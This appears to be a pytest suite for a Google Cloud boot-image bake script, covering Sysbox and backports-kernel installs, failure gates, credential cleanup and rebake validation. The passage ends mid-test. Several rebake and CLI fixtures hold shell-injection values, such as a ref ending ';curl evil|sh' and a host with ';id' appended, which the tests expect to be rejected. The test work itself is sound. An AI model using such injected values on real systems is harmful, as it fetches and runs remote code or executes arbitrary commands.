"""scripts/bake_batch_boot_image.py installs Sysbox only when asked to."""

from __future__ import annotations

import importlib.util
import json
import re
import subprocess
import sys
from concurrent.futures import Future
from pathlib import Path
from typing import Any
from unittest.mock import Mock

import pytest

SCRIPTS = Path(__file__).resolve().parents[3] / "scripts"
REF = "us-east1-docker.pkg.dev/p/r/env@sha256:" + "a" * 64


def _load(monkeypatch):
    """Import the script as a module, registered only for the calling test."""
    monkeypatch.syspath_prepend(str(SCRIPTS))
    import release_report_wait

    monkeypatch.setattr(release_report_wait, "_subscribe", lambda token: _shutdown)
    spec = importlib.util.spec_from_file_location(
        "bake_batch_boot_image", SCRIPTS / "bake_batch_boot_image.py"
    )
    assert spec and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    monkeypatch.setitem(sys.modules, spec.name, module)
    spec.loader.exec_module(module)
    return module


def _shutdown(subscription, receive):
    """Deliver a queued GCE shutdown before the stream closes."""
    event = {
        "resource": {
            "type": "gce_instance",
            "labels": {"instance_id": "123", "zone": "us-east1-b"},
        },
        "protoPayload": {"methodName": "compute.instances.guestTerminate"},
    }
    receive(Mock(data=json.dumps(event).encode(), attributes={}))
    stream: Future[None] = Future()
    stream.set_result(None)
    return stream


def _vm_result(args):
    """Return the ID on creation and the stopped resource on describe."""
    if "instances" in args and "create" in args:
        return subprocess.CompletedProcess(args, 0, "123\n")
    return subprocess.CompletedProcess(args, 0, '{"id":"123","status":"TERMINATED"}')


def _startup_script(monkeypatch, extra: list[str]) -> str:
    """The startup script the bake hands to gcloud, with every gcloud call faked."""
    module = _load(monkeypatch)
    seen: list[str] = []

    def run(args, **kwargs):
        """Record the startup script of the instance create; report the VM stopped."""
        if kwargs.get("input"):
            seen.append(kwargs["input"])
        return _vm_result(args)

    monkeypatch.setattr(module, "run", run)
    monkeypatch.setattr(
        module.subprocess,
        "run",
        lambda args, **kwargs: subprocess.CompletedProcess(args, 0, "ok\n"),
    )
    argv = ["bake", "--project", "p", "--zone", "us-east1-b", "--subnetwork", "s"]
    argv += ["--service-account", "sa", "--family", "ge-batch-x", *extra, REF]
    monkeypatch.setattr(sys, "argv", argv)
    assert module.main() == 0
    (script,) = seen
    return script


def test_sysbox_installs_before_the_registry_login(monkeypatch):
    """--sysbox pins the package by digest and installs it before any image pulls."""
    script = _startup_script(monkeypatch, ["--sysbox"])
    install = script.index("sysbox-ce_0.7.1")
    assert "sha256sum -c -" in script
    assert "fuse3" in script
    assert install < script.index("docker login") < script.index("docker pull")


def test_sysbox_bake_fails_unless_the_services_run_and_docker_lists_the_runtime(
    monkeypatch,
):
    """Both gates sit after the install and before the login, and stay pipefail-safe."""
    script = _startup_script(monkeypatch, ["--sysbox"])
    install = script.index("sysbox-ce_0.7.1")
    start = script.index("systemctl start sysbox-mgr sysbox-fs")
    mgr = script.index("systemctl is-active sysbox-mgr\n")
    fs = script.index("systemctl is-active sysbox-fs\n")
    runtime = script.index("""grep '"sysbox-runc"' >/dev/null""")
    assert install < start < mgr < fs < runtime < script.index("docker login")
    assert "fuse3=3.14.0-4 libfuse3-3=3.14.0-4" in script
    assert "set -euo pipefail" in script
    assert "grep -q" not in script


def test_without_sysbox_the_image_carries_no_runtime(monkeypatch):
    """The default bake installs nothing of Sysbox or fuse3."""
    script = _startup_script(monkeypatch, [])
    assert "sysbox" not in script
    assert "fuse3" not in script
    assert "docker login" in script


STUB = "#!/bin/sh\ncat >/dev/null 2>&1\nexit 0\n"
SHA256SUM = '#!/bin/sh\ncat >/dev/null 2>&1\n[ -n "$FAIL_SHA" ] && exit 1\nexit 0\n'
LOGGED = (
    '#!/bin/sh\ncat >/dev/null 2>&1\necho "$(basename "$0") $*" >> "$CALLS"\n'
    "echo token\n"
)
SYSTEMCTL = (
    '#!/bin/sh\n[ "$1" = is-active ] && [ "$2" = "$FAIL_UNIT" ] && exit 3\nexit 0\n'
)
DOCKER = (
    '#!/bin/sh\n[ -n "$NO_RUNTIME" ] && echo \'{"runc":{}}\' && exit 0\n'
    'echo \'{"runc":{},"sysbox-runc":{}}\'\n'
)


@pytest.mark.parametrize(
    ("env", "reached"),
    [
        ({}, True),
        ({"FAIL_UNIT": "sysbox-mgr"}, False),
        ({"FAIL_UNIT": "sysbox-fs"}, False),
        ({"NO_RUNTIME": "1"}, False),
        ({"FAIL_SHA": "1"}, False),
    ],
    ids=["all-up", "mgr-down", "fs-down", "no-runtime", "bad-checksum"],
)
def test_the_install_block_stops_on_any_failed_gate(
    monkeypatch, tmp_path, env, reached
):
    """Run the block with stand-in commands: one failed gate stops it before the end."""
    module = _load(monkeypatch)
    stubs = tmp_path / "bin"
    stubs.mkdir()
    _stubs(stubs)
    done = subprocess.run(
        [
            "bash",
            "-c",
            "set -euo pipefail\n" + module.SYSBOX_INSTALL + "echo REACHED\n",
        ],
        env={"PATH": f"{stubs}:/usr/bin:/bin", **env},
        stdin=subprocess.DEVNULL,
        capture_output=True,
        text=True,
        check=False,
    )
    assert ("REACHED" in done.stdout) is reached, done.stderr
    assert (done.returncode == 0) is reached


def _stubs(stubs: Path) -> None:
    """Stand-ins for every command the startup script runs; curl and shutdown log."""
    bodies = {"systemctl": SYSTEMCTL, "docker": DOCKER, "sha256sum": SHA256SUM}
    bodies |= {name: LOGGED for name in ("curl", "shutdown", "python3")}
    bodies |= {name: STUB for name in ("apt-get", "fusermount3", "rm", "sync")}
    for name, body in bodies.items():
        (stubs / name).write_text(body)
        (stubs / name).chmod(0o755)


@pytest.mark.parametrize(
    ("env", "status"),
    [({}, "ok"), ({"FAIL_UNIT": "sysbox-fs"}, "failed"), ({"FAIL_SHA": "1"}, "failed")],
    ids=["baked", "unit-down", "bad-checksum"],
)
def test_a_failed_bake_reports_and_stops_its_vm(monkeypatch, tmp_path, env, status):
    """The whole startup script: a failure reports "failed" and shuts the VM down."""
    module = _load(monkeypatch)
    stubs = tmp_path / "bin"
    stubs.mkdir()
    _stubs(stubs)
    calls = tmp_path / "calls"
    script = module.startup_script(
        host="h",
        refs=[REF],
        sysbox=True,
    )
    subprocess.run(
        ["bash", "-c", script],
        env={"PATH": f"{stubs}:/usr/bin:/bin", "CALLS": str(calls), **env},
        stdin=subprocess.DEVNULL,
        capture_output=True,
        check=False,
    )
    logged = calls.read_text()
    assert f"-d {status} " in logged
    other = "failed" if status == "ok" else "ok"
    assert f"-d {other} " not in logged
    assert "shutdown -h now" in logged


def test_kernel_6_12_flag_installs_backports_kernel_and_allows_zero_refs(monkeypatch):
    """--kernel-6-12 installs bookworm-backports 6.12 kernel, headers, gcc/dkms."""
    module = _load(monkeypatch)
    seen: list[str] = []

    def run(args, **kwargs):
        """Record the startup script of the kernel bake; report the VM stopped."""
        if kwargs.get("input"):
            seen.append(kwargs["input"])
        return _vm_result(args)

    monkeypatch.setattr(module, "run", run)
    monkeypatch.setattr(
        module.subprocess,
        "run",
        lambda args, **kwargs: subprocess.CompletedProcess(args, 0, "ok\n"),
    )
    argv = ["bake", "--project", "p", "--zone", "us-east1-b", "--subnetwork", "s"]
    argv += [
        "--service-account",
        "sa",
        "--family",
        "ge-batch-kernel-6-12",
        "--kernel-6-12",
    ]
    monkeypatch.setattr(sys, "argv", argv)
    assert module.main() == 0
    (script,) = seen
    assert "bookworm-backports" in script
    assert "linux-image-cloud-amd64=6.12.95-1~bpo12+1" in script
    assert "linux-headers-cloud-amd64=6.12.95-1~bpo12+1" in script
    assert "gcc=4:12.2.0-3" in script and "dkms=3.0.10-8+deb12u1" in script
    assert (
        script.index("apt-get install -y -qq -t bookworm-backports")
        < script.index("update-grub")
        < script.index("-d ok")
    )
    assert "docker login" not in script


def test_default_bake_installs_no_backports_kernel(monkeypatch):
    """Default bake omits bookworm-backports kernel changes."""
    script = _startup_script(monkeypatch, [])
    assert "bookworm-backports" not in script
    assert "linux-image-cloud-amd64" not in script


def test_cli_requires_refs_unless_kernel_6_12(monkeypatch):
    """Running main() without refs or --kernel-6-12 exits before any gcloud call."""
    module = _load(monkeypatch)
    called: list[list[str]] = []

    def fail_if_called(args, **_kwargs):
        """Record any unexpected gcloud call before argparse rejects empty refs."""
        called.append(args)
        raise AssertionError("gcloud must not run without refs or --kernel-6-12")

    monkeypatch.setattr(module, "run", fail_if_called)
    monkeypatch.setattr(
        sys,
        "argv",
        [
            "bake",
            "--project",
            "p",
            "--zone",
            "us-east1-b",
            "--subnetwork",
            "s",
            "--service-account",
            "sa",
            "--family",
            "ge-batch-x",
        ],
    )
    with pytest.raises(SystemExit) as exc:
        module.main()
    assert exc.value.code != 0
    assert called == []


@pytest.mark.parametrize(
    "fail_arg",
    ["bookworm-backports", "dkms="],
    ids=["kernel-apt-fail", "driver-tools-apt-fail"],
)
def test_kernel_6_12_failed_install_exits_nonzero_without_image(
    monkeypatch, tmp_path, fail_arg
):
    """Failed apt-get or tool install reports `failed`, exits non-zero, no image."""
    module = _load(monkeypatch)
    stubs = tmp_path / "bin"
    stubs.mkdir()
    _stubs(stubs)
    (stubs / "update-grub").write_text(STUB)
    (stubs / "update-grub").chmod(0o755)
    (stubs / "apt-get").write_text(
        f'#!/bin/sh\necho "$*" | grep -F -- "{fail_arg}" >/dev/null'
        " && exit 100\nexit 0\n"
    )
    (stubs / "apt-get").chmod(0o755)

    calls = tmp_path / "calls"
    commands: list[list[str]] = []
    guest_status = "missing"
    real_run = subprocess.run

    def run(args, **kwargs):
        """Execute startup script with failing apt-get; track every gcloud call."""
        nonlocal guest_status
        commands.append(args)
        if kwargs.get("input"):
            body = kwargs["input"].replace(
                "/etc/apt/sources.list.d/backports.list",
                str(tmp_path / "backports.list"),
            )
            real_run(
                ["bash", "-c", body],
                env={"PATH": f"{stubs}:/usr/bin:/bin", "CALLS": str(calls)},
                stdin=subprocess.DEVNULL,
                capture_output=True,
                check=False,
            )
            logged = calls.read_text()
            guest_status = "ok" if "-d ok " in logged else "failed"
        return _vm_result(args)

    def get_guest_attribute(args, **_kwargs):
        """Return the guest-attribute status written by the executed startup script."""
        return subprocess.CompletedProcess(args, 0, f"{guest_status}\n")

    monkeypatch.setattr(module, "run", run)
    monkeypatch.setattr(module.subprocess, "run", get_guest_attribute)
    monkeypatch.setattr(
        sys,
        "argv",
        [
            "bake",
            "--project",
            "p",
            "--zone",
            "us-east1-b",
            "--subnetwork",
            "s",
            "--service-account",
            "sa",
            "--family",
            "ge-batch-kernel-6-12",
            "--kernel-6-12",
        ],
    )
    with pytest.raises(SystemExit) as exc:
        module.main()
    assert exc.value.code != 0
    assert "-d failed " in calls.read_text()
    assert "-d ok " not in calls.read_text()
    assert not any("images" in cmd and "create" in cmd for cmd in commands)


def test_bake_records_recipe_in_image_description_and_rebake_reuses_it(monkeypatch):
    """Normal bake stamps its resolved base and recipe; --rebake replays it."""
    module = _load(monkeypatch)
    source_name = {"value": "batch-debian-12-official-20261130-00-p01"}
    stored_description = {"value": ""}
    commands: list[list[str]] = []
    scripts: list[str] = []

    def run(args, **kwargs):
        """Fake gcloud describe-from-family, instance lifecycle, and image create."""
        commands.append(args)
        if kwargs.get("input"):
            scripts.append(kwargs["input"])
        if "describe-from-family" in args:
            family = args[args.index("describe-from-family") + 1]
            if family == module.SOURCE_IMAGE_FAMILY:
                payload = {"name": source_name["value"]}
            else:
                payload = {
                    "name": f"{family}-old",
                    "description": stored_description["value"],
                }
            return subprocess.CompletedProcess(args, 0, json.dumps(payload))
        if "images" in args and "create" in args:
            desc_arg = next(a for a in args if a.startswith("--description="))
            stored_description["value"] = desc_arg.removeprefix("--description=")
            return subprocess.CompletedProcess(args, 0, "")
        return _vm_result(args)

    monkeypatch.setattr(module, "run", run)
    monkeypatch.setattr(
        module.subprocess,
        "run",
        lambda args, **kwargs: subprocess.CompletedProcess(args, 0, "ok\n"),
    )

    monkeypatch.setattr(
        sys,
        "argv",
        [
            "bake",
            "--project",
            "p",
            "--zone",
            "us-east1-b",
            "--subnetwork",
            "s",
            "--service-account",
            "sa",
            "--family",
            "ge-batch-x",
            "--disk-gb",
            "100",
            "--sysbox",
            REF,
        ],
    )
    assert module.main() == 0
    first_create = next(c for c in commands if "instances" in c and "create" in c)
    assert f"--image={source_name['value']}" in first_create
    assert "--boot-disk-size=100GB" in first_create
    recorded = json.loads(stored_description["value"])
    assert recorded == {
        "schema": 1,
        "source_image": "batch-debian-12-official-20261130-00-p01",
        "registry_host": "us-east1-docker.pkg.dev",
        "disk_gb": 100,
        "sysbox": True,
        "kernel_6_12": False,
        "refs": [REF],
    }

    commands.clear()
    scripts.clear()
    source_name["value"] = "batch-debian-12-official-20261215-00-p01"
    monkeypatch.setattr(
        sys,
        "argv",
        [
            "bake",
            "--project",
            "p",
            "--zone",
            "us-east1-b",
            "--subnetwork",
            "s",
            "--service-account",
            "sa",
            "--family",
            "ge-batch-x",
            "--rebake",
        ],
    )
    assert module.main() == 0
    rebake_create = next(c for c in commands if "instances" in c and "create" in c)
    assert "--image=batch-debian-12-official-20261215-00-p01" in rebake_create
    assert "--boot-disk-size=100GB" in rebake_create
    assert "sysbox-ce_0.7.1" in scripts[0]
    assert REF in scripts[0]
    updated = json.loads(stored_description["value"])
    assert updated == {
        **recorded,
        "source_image": "batch-debian-12-official-20261215-00-p01",
    }


@pytest.mark.parametrize(
    "description",
    [
        "",
        "not json",
        json.dumps(
            {
                "schema": 2,
                "registry_host": "us-east1-docker.pkg.dev",
                "disk_gb": 50,
                "sysbox": False,
                "kernel_6_12": False,
                "refs": [REF],
            }
        ),
        json.dumps(
            {
                "registry_host": "us-east1-docker.pkg.dev",
                "disk_gb": 50,
                "sysbox": False,
                "kernel_6_12": False,
                "refs": [REF],
            }
        ),
        json.dumps(
            {
                "schema": True,
                "registry_host": "us-east1-docker.pkg.dev",
                "disk_gb": 50,
                "sysbox": False,
                "kernel_6_12": False,
                "refs": [REF],
            }
        ),
        json.dumps(
            {
                "schema": 1,
                "registry_host": "evil.example.com",
                "disk_gb": 50,
                "sysbox": False,
                "kernel_6_12": False,
                "refs": ["evil.example.com/p/r/env@sha256:" + "a" * 64],
            }
        ),
        json.dumps(
            {
                "schema": 1,
                "registry_host": "us-east1-docker.pkg.dev",
                "disk_gb": 50,
                "sysbox": False,
                "kernel_6_12": False,
                "refs": ["europe-west1-docker.pkg.dev/p/r/env@sha256:" + "a" * 64],
            }
        ),
        json.dumps(
            {
                "schema": 1,
                "registry_host": "us-east1-docker.pkg.dev",
                "disk_gb": 50,
                "sysbox": False,
                "kernel_6_12": False,
                "refs": ["us-east1-docker.pkg.dev/p/r/env:latest"],
            }
        ),
        json.dumps(
            {
                "schema": 1,
                "registry_host": "us-east1-docker.pkg.dev",
                "disk_gb": 50,
                "sysbox": False,
                "kernel_6_12": False,
                "refs": ["us-east1-docker.pkg.dev/p/r/env@sha256:;curl evil|sh"],
            }
        ),
        json.dumps(
            {
                "schema": 1,
                "registry_host": "us-east1-docker.pkg.dev;id",
                "disk_gb": 50,
                "sysbox": False,
                "kernel_6_12": False,
                "refs": [REF],
            }
        ),
        json.dumps(
            {
                "schema": 1,
                "registry_host": "us-east1-docker.pkg.dev",
                "disk_gb": True,
                "sysbox": False,
                "kernel_6_12": False,
                "refs": [REF],
            }
        ),
        json.dumps(
            {
                "schema": 1,
                "registry_host": "us-east1-docker.pkg.dev",
                "disk_gb": 50,
                "sysbox": False,
                "kernel_6_12": False,
                "refs": [],
            }
        ),
        json.dumps(
            {
                "schema": 1,
                "registry_host": "us-east1-docker.pkg.dev",
                "disk_gb": 0,
                "sysbox": False,
                "kernel_6_12": True,
                "refs": [],
            }
        ),
    ],
    ids=[
        "empty",
        "bad-json",
        "wrong-schema",
        "missing-schema",
        "bool-schema",
        "non-ar-host",
        "mismatched-ref-host",
        "unpinned-ref",
        "shell-injection-ref",
        "shell-injection-host",
        "bool-disk-gb",
        "empty-refs",
        "non-positive-disk",
    ],
)
def test_rebake_fails_closed_without_valid_recorded_recipe(monkeypatch, description):
    """--rebake refuses to launch a bake VM if the family lacks a valid recipe."""
    module = _load(monkeypatch)
    commands: list[list[str]] = []

    def run(args, **_kwargs):
        """Return the test description on family lookup and record all calls."""
        commands.append(args)
        return subprocess.CompletedProcess(
            args, 0, json.dumps({"name": "ge-batch-x-old", "description": description})
        )

    monkeypatch.setattr(module, "run", run)
    monkeypatch.setattr(
        sys,
        "argv",
        [
            "bake",
            "--project",
            "p",
            "--zone",
            "us-east1-b",
            "--subnetwork",
            "s",
            "--service-account",
            "sa",
            "--family",
            "ge-batch-x",
            "--rebake",
        ],
    )
    with pytest.raises(SystemExit) as exc:
        module.main()
    assert "cannot rebake family" in str(exc.value.code)
    assert any("describe-from-family" in cmd for cmd in commands)
    assert not any("instances" in cmd and "create" in cmd for cmd in commands)


@pytest.mark.parametrize(
    "extra",
    [
        [REF],
        ["--sysbox"],
        ["--kernel-6-12"],
        ["--disk-gb", "80"],
        ["--registry-host", "other.pkg.dev"],
    ],
)
def test_rebake_refuses_conflicting_recipe_options(monkeypatch, extra):
    """--rebake refuses explicit recipe flags or refs before any gcloud call."""
    module = _load(monkeypatch)
    called: list[list[str]] = []

    def fail_if_called(args, **_kwargs):
        """Ensure gcloud is never invoked when CLI options conflict."""
        called.append(args)
        raise AssertionError("gcloud must not run on conflicting --rebake flags")

    monkeypatch.setattr(module, "run", fail_if_called)
    monkeypatch.setattr(
        sys,
        "argv",
        [
            "bake",
            "--project",
            "p",
            "--zone",
            "us-east1-b",
            "--subnetwork",
            "s",
            "--service-account",
            "sa",
            "--family",
            "ge-batch-x",
            "--rebake",
            *extra,
        ],
    )
    with pytest.raises(SystemExit) as exc:
        module.main()
    assert "--rebake cannot be combined" in str(exc.value.code)
    assert called == []


def test_bake_rejects_shell_metacharacters_in_cli_refs_and_host(monkeypatch):
    """CLI rejects invalid/non-AR hosts and refs before any gcloud call."""
    module = _load(monkeypatch)
    called: list[list[str]] = []

    def fail_if_called(args, **_kwargs):
        """Fail immediately if invalid inputs ever reach gcloud."""
        called.append(args)
        raise AssertionError("gcloud must not run on invalid CLI inputs")

    monkeypatch.setattr(module, "run", fail_if_called)
    for bad_args, match in (
        (["--registry-host", "bad;host", REF], "invalid Artifact Registry host"),
        (
            ["--registry-host", "evil.example.com", REF],
            "invalid Artifact Registry host",
        ),
        (
            ["--registry-host", "registry..docker.pkg.dev", REF],
            "invalid Artifact Registry host",
        ),
        (
            ["us-east1-docker.pkg.dev/p/r/env@sha256:short"],
            "refs must be digest-pinned refs under",
        ),
        (
            ["us-east1-docker.pkg.dev/p/r/env@sha256:" + "a" * 64 + " ;id"],
            "refs must be digest-pinned refs under",
        ),
    ):
        monkeypatch.setattr(
            sys,
            "argv",
            [
                "bake",
                "--project",
                "p",
                "--zone",
                "us-east1-b",
                "--subnetwork",
                "s",
                "--service-account",
                "sa",
                "--family",
                "ge-batch-x",
                *bad_args,
            ],
        )
        with pytest.raises(SystemExit) as exc:
            module.main()
        assert match in str(exc.value.code)
    assert called == []
    # Valid tagged Artifact Registry digest refs remain accepted.
    tagged = "us-east1-docker.pkg.dev/p/r/env:v1@sha256:" + "b" * 64
    assert module._validate_refs(
        [tagged], host="us-east1-docker.pkg.dev", kernel_6_12=False
    ) == (tagged,)


def test_bake_warns_and_omits_description_when_recipe_exceeds_gce_cap(
    monkeypatch, capsys
):
    """Oversized ref lists warn and still bake without --description."""
    module = _load(monkeypatch)
    commands: list[list[str]] = []

    def run(args, **_kwargs):
        """Record gcloud invocations and simulate a successful bake."""
        commands.append(args)
        if "describe-from-family" in args:
            return subprocess.CompletedProcess(
                args,
                0,
                json.dumps({"name": "batch-debian-12-official-20261130-00-p01"}),
            )
        return _vm_result(args)

    monkeypatch.setattr(module, "run", run)
    monkeypatch.setattr(
        module.subprocess,
        "run",
        lambda args, **_kwargs: subprocess.CompletedProcess(args, 0, "ok\n"),
    )
    many_refs = [
        f"us-east1-docker.pkg.dev/proj/repo/img-{i}@sha256:" + f"{i:064x}"
        for i in range(25)
    ]
    monkeypatch.setattr(
        sys,
        "argv",
        [
            "bake",
            "--project",
            "p",
            "--zone",
            "us-east1-b",
            "--subnetwork",
            "s",
            "--service-account",
            "sa",
            "--family",
            "ge-batch-big",
            *many_refs,
        ],
    )
    assert module.main() == 0
    err = capsys.readouterr().err
    assert "warning: bake recipe exceeds" in err
    assert "--rebake unavailable; run a regular bake with full refs" in err
    create_img = next(c for c in commands if "images" in c and "create" in c)
    assert not any(arg.startswith("--description=") for arg in create_img)


def test_rebake_kernel_only_and_missing_family_error(monkeypatch):
    """--rebake supports zero-ref --kernel-6-12 recipes and formats gcloud errors."""
    module = _load(monkeypatch)
    scripts: list[str] = []
    kernel_desc = json.dumps(
        {
            "schema": 1,
            "source_image": "batch-debian-12-official-20261101-00-p01",
            "registry_host": "us-east1-docker.pkg.dev",
            "disk_gb": 50,
            "sysbox": False,
            "kernel_6_12": True,
            "refs": [],
        }
    )

    def run_ok(args, **kwargs):
        """Return a kernel-only recipe on family lookup and succeed."""
        if kwargs.get("input"):
            scripts.append(kwargs["input"])
        if "describe-from-family" in args:
            family = args[args.index("describe-from-family") + 1]
            payload = (
                {"name": "batch-debian-12-official-20261130-00-p01"}
                if family == module.SOURCE_IMAGE_FAMILY
                else {"name": "ge-batch-kernel-6-12-old", "description": kernel_desc}
            )
            return subprocess.CompletedProcess(args, 0, json.dumps(payload))
        return _vm_result(args)

    monkeypatch.setattr(module, "run", run_ok)
    monkeypatch.setattr(
        module.subprocess,
        "run",
        lambda args, **_kwargs: subprocess.CompletedProcess(args, 0, "ok\n"),
    )
    monkeypatch.setattr(
        sys,
        "argv",
        [
            "bake",
            "--project",
            "p",
            "--zone",
            "us-east1-b",
            "--subnetwork",
            "s",
            "--service-account",
            "sa",
            "--family",
            "ge-batch-kernel-6-12",
            "--rebake",
        ],
    )
    assert module.main() == 0
    assert "bookworm-backports" in scripts[0] and "docker login" not in scripts[0]

    def run_missing(args, **_kwargs):
        """Simulate gcloud failing because the image family does not exist."""
        raise subprocess.CalledProcessError(1, args, stderr="ERROR: not found")

    monkeypatch.setattr(module, "run", run_missing)
    with pytest.raises(SystemExit) as exc:
        module.main()
    assert "failed to inspect image family" in str(exc.value.code)
    assert "ERROR: not found" in str(exc.value.code)


def test_published_image_is_reported_before_vm_delete_failure(monkeypatch, capsys):
    """Published image reference prints before VM cleanup even if VM delete fails."""
    module = _load(monkeypatch)

    def run(args, **_kwargs):
        """Succeed through image creation and fail when deleting the bake VM."""
        if "describe-from-family" in args:
            return subprocess.CompletedProcess(
                args,
                0,
                json.dumps({"name": "batch-debian-12-official-20261130-00-p01"}),
            )
        if "instances" in args and "delete" in args:
            raise subprocess.CalledProcessError(1, args, stderr="delete denied")
        return _vm_result(args)

    monkeypatch.setattr(module, "run", run)
    monkeypatch.setattr(
        module.subprocess,
        "run",
        lambda args, **_kwargs: subprocess.CompletedProcess(args, 0, "ok\n"),
    )
    monkeypatch.setattr(
        sys,
        "argv",
        [
            "bake",
            "--project",
            "p",
            "--zone",
            "us-east1-b",
            "--subnetwork",
            "s",
            "--service-account",
            "sa",
            "--family",
            "ge-batch-x",
            REF,
        ],
    )
    with pytest.raises((SystemExit, subprocess.CalledProcessError)) as exc:
        module.main()
    out = capsys.readouterr().out
    assert "boot image: projects/p/global/images/ge-batch-x-" in out
    assert isinstance(exc.value, SystemExit)
    assert "published ge-batch-x-" in str(exc.value.code)
    assert "failed to delete bake VM ge-bake-" in str(exc.value.code)


@pytest.mark.parametrize("family", ["ge-batch-" + "a" * 40, "f" * 63])
def test_image_name_fits_gce_63_chars_and_the_family_flag_stays_whole(
    monkeypatch, family
):
    """CodeRabbit: a 49-char family made a 65-char image name, which GCE rejects."""
    module = _load(monkeypatch)
    created: list[list[str]] = []

    def run(args, **_kwargs):
        """Keep the image-create command; report the VM stopped."""
        if "describe-from-family" in args:
            return subprocess.CompletedProcess(
                args,
                0,
                json.dumps({"name": "batch-debian-12-official-20261130-00-p01"}),
            )
        if "images" in args and "create" in args:
            created.append(args)
        return _vm_result(args)

    monkeypatch.setattr(module, "run", run)
    monkeypatch.setattr(
        module.subprocess,
        "run",
        lambda args, **_kwargs: subprocess.CompletedProcess(args, 0, "ok\n"),
    )
    argv = ["bake", "--project", "p", "--zone", "us-east1-b", "--subnetwork", "s"]
    argv += ["--service-account", "sa", "--family", family, REF]
    monkeypatch.setattr(sys, "argv", argv)

    assert module.main() == 0

    (command,) = created
    name = command[command.index("create") + 1]
    assert len(name) <= 63
    assert re.fullmatch(r"[a-z0-9-]+-\d{8}-\d{6}", name)
    assert family.startswith(name.rsplit("-", 2)[0])
    assert f"--family={family}" in command


def test_failed_docker_pull_cleans_up_registry_credentials_before_shutdown(
    monkeypatch, tmp_path
):
    """A failed docker pull logs out and deletes /root/.docker before VM shutdown."""
    module = _load(monkeypatch)
    stubs = tmp_path / "bin"
    stubs.mkdir()
    _stubs(stubs)
    (stubs / "docker").write_text(
        '#!/bin/sh\necho "docker $*" >> "$CALLS"\n[ "$1" = pull ] && exit 1\nexit 0\n'
    )
    (stubs / "docker").chmod(0o755)
    (stubs / "rm").write_text('#!/bin/sh\necho "rm $*" >> "$CALLS"\nexit 0\n')
    (stubs / "rm").chmod(0o755)
    calls = tmp_path / "calls"
    script = module.startup_script(host="us-east1-docker.pkg.dev", refs=[REF])
    subprocess.run(
        ["bash", "-c", script],
        env={"PATH": f"{stubs}:/usr/bin:/bin", "CALLS": str(calls)},
        stdin=subprocess.DEVNULL,
        capture_output=True,
        check=False,
    )
    logged = calls.read_text()
    assert (
        "docker login -u oauth2accesstoken --password-stdin https://us-east1-docker.pkg.dev"
        in logged
    )
    logout_idx = logged.index("docker logout https://us-east1-docker.pkg.dev")
    rm_idx = logged.index("rm -rf /root/.docker")
    shutdown_idx = logged.index("shutdown -h now")
    assert logout_idx < shutdown_idx
    assert rm_idx < shutdown_idx
    assert "-d failed " in logged


def _bake_args(monkeypatch, *extra):
    """Set up a normal bake under the operator's active project."""
    monkeypatch.setattr(
        sys,
        "argv",
        [
            "bake",
            "--project",
            "p",
            "--zone",
            "us-east1-b",
            "--subnetwork",
            "s",
            "--service-account",
            "sa",
            "--family",
            "ge-batch-x",
            *extra,
            REF,
        ],
    )


def test_bake_subscribes_before_creation_and_waits_for_its_vm(monkeypatch):
    """A fast shutdown must queue before the pull starts, even with concurrent bakes."""
    monkeypatch.syspath_prepend(str(SCRIPTS))
    import release_report_wait

    module = _load(monkeypatch)
    calls = []

    def gcloud(args, **kwargs):
        """Return a newly created VM and its final status, recording the order."""
        cmd = args[4:]
        calls.append(cmd)
        output = {
            ("instances", "create"): "123\n",
            ("instances", "describe"): '{"id":"123","status":"TERMINATED"}',
            ("instances", "get-guest-attributes"): "ok\n",
            ("auth", "print-access-token"): "test-token\n",
        }.get(tuple(cmd[1:3] if cmd[0] == "compute" else cmd[:2]), "{}")
        return subprocess.CompletedProcess(args, 0, output)

    def wait(subscribe, subscription, answers, timeout):
        """Offer malformed, foreign and matching shutdown records in delivery order."""
        calls.append(["pull", subscription])
        assert timeout == 3600
        event: dict[str, Any] = {
            "resource": {
                "type": "gce_instance",
                "labels": {"instance_id": "456", "zone": "us-east1-b"},
            },
            "protoPayload": {"methodName": "compute.instances.guestTerminate"},
        }
        assert not answers("broken", {})
        assert not answers('{"resource":null}', {})
        assert not answers(json.dumps(event), {})
        event["resource"]["labels"]["instance_id"] = "123"
        event["resource"]["labels"]["zone"] = "us-west1-a"
        assert not answers(json.dumps(event), {})
        event["resource"]["labels"]["zone"] = "us-east1-b"
        assert answers(json.dumps(event), {})
        event["protoPayload"]["methodName"] = "v1.compute.instances.start"
        event["operation"] = {"last": True}
        assert not answers(json.dumps(event), {})
        event["protoPayload"]["methodName"] = "beta.compute.instances.stop"
        event["operation"] = {"first": True}
        assert not answers(json.dumps(event), {})
        event["operation"] = {"last": True}
        assert answers(json.dumps(event), {})
        return json.dumps(event), ""

    monkeypatch.setattr(module.subprocess, "run", gcloud)
    monkeypatch.setattr(release_report_wait, "_subscribe", lambda token: None)
    monkeypatch.setattr(release_report_wait, "wait_for_report", wait)
    _bake_args(monkeypatch)
    assert module.main() == 0
    actions = [cmd for cmd in calls if cmd[0] != "auth"]
    assert actions[1][:3] == ["pubsub", "subscriptions", "create"]
    assert "--topic=ge-batch-bake-events" in actions[1]
    subscription = actions[1][3]
    assert actions[2][:3] == ["compute", "instances", "create"]
    assert "--format=value(id)" in actions[2]
    assert actions[3] == ["pull", f"projects/p/subscriptions/{subscription}"]
    assert [cmd[:3] for cmd in actions[4:] if cmd[0] == "compute"] == [
        ["compute", "instances", "describe"],
        ["compute", "instances", "get-guest-attributes"],
        ["compute", "images", "create"],
        ["compute", "instances", "delete"],
    ]
    assert [cmd for cmd in actions[4:] if cmd[0] == "pubsub"] == [
        ["pubsub", "subscriptions", "delete", subscription]
    ]


@pytest.mark.parametrize(
    ("failure", "message", "describes"),
    [
        ("vm-create", "instances", 0),
        ("refused", "denied", 0),
        ("timeout", "within an hour", 0),
        ("running", "shutdown", 1),
        ("replaced", "shutdown", 1),
        ("failed", "did not report ok", 1),
        ("missing", "did not report ok", 1),
    ],
)
def test_failed_bake_releases_subscription_and_keeps_disk(
    monkeypatch, failure, message, describes
):
    """A missed event, unconfirmed stop or failed guest cannot publish or delete."""
    module = _load(monkeypatch)
    _bake_args(monkeypatch)
    calls = []

    def gcloud(args, **kwargs):
        """Vary the VM lifecycle while leaving the subscriber cleanup observable."""
        cmd = args[4:]
        calls.append(cmd)
        if cmd[:3] == ["compute", "instances", "create"] and failure == "vm-create":
            raise subprocess.CalledProcessError(1, args)
        if "describe-from-family" in cmd:
            return subprocess.CompletedProcess(args, 0, "{}")
        if "describe" in cmd:
            vm = {
                "id": "456" if failure == "replaced" else "123",
